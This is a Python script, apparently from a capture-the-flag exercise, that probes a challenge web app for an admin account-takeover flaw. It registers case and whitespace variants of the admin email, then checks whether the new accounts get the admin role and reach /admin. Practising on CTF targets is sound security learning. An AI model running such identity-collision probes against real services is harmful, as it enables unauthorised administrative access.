"""Case/whitespace variants of the admin address."""

from __future__ import annotations

import re
import secrets
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://80-ebf9af88-e824-459d-89c7-b5b4757bdcb8.challenge.ctfplus.cn"


def call(path: str, fields: dict | None = None, cookie: str = "") -> tuple[int, str, str]:
    data = urllib.parse.urlencode(fields).encode() if fields is not None else None
    for _ in range(8):
        req = urllib.request.Request(BASE + path, data=data, method="POST" if data else "GET")
        if data:
            req.add_header("Content-Type", "application/x-www-form-urlencoded")
        req.add_header("User-Agent", "Mozilla/5.0")
        if cookie:
            req.add_header("Cookie", cookie)
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                jar = "; ".join(h.split(";")[0] for h in (resp.headers.get_all("Set-Cookie") or []))
                return resp.status, resp.read().decode("utf-8", "replace"), jar
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace"), ""
        except Exception:
            time.sleep(3)
    return -1, "unreachable", ""


def msg(body: str) -> str:
    hits = re.findall(r'<p class="msg[^"]*">(.*?)</p>', body, re.S)
    return " / ".join(re.sub(r"\s+", " ", h).strip() for h in hits)[:140]


variants = [
    "ADMIN@account.local",
    "Admin@account.local",
    "admin@Account.local",
    "admin@account.local.",
    "admin@account.local ",
    "admin@account.local\t",
]

for email in variants:
    pw = "Pw" + secrets.token_hex(4)
    status, body, jar = call("/register", {"email": email, "password": pw})
    print(f"register {email!r:28} {status} {msg(body)}")
    if status in (200, 302):
        status2, body2, jar2 = call("/login", {"email": email, "password": pw})
        print(f"  login {status2}")
        if status2 == 302:
            prof = call("/profile", None, jar2 or jar)[1]
            m = re.search(r"角色：(.*?)</p>", prof)
            print("  role:", m.group(1) if m else "?")
            adm = call("/admin", None, jar2 or jar)
            print("  admin:", adm[0], msg(adm[1]))
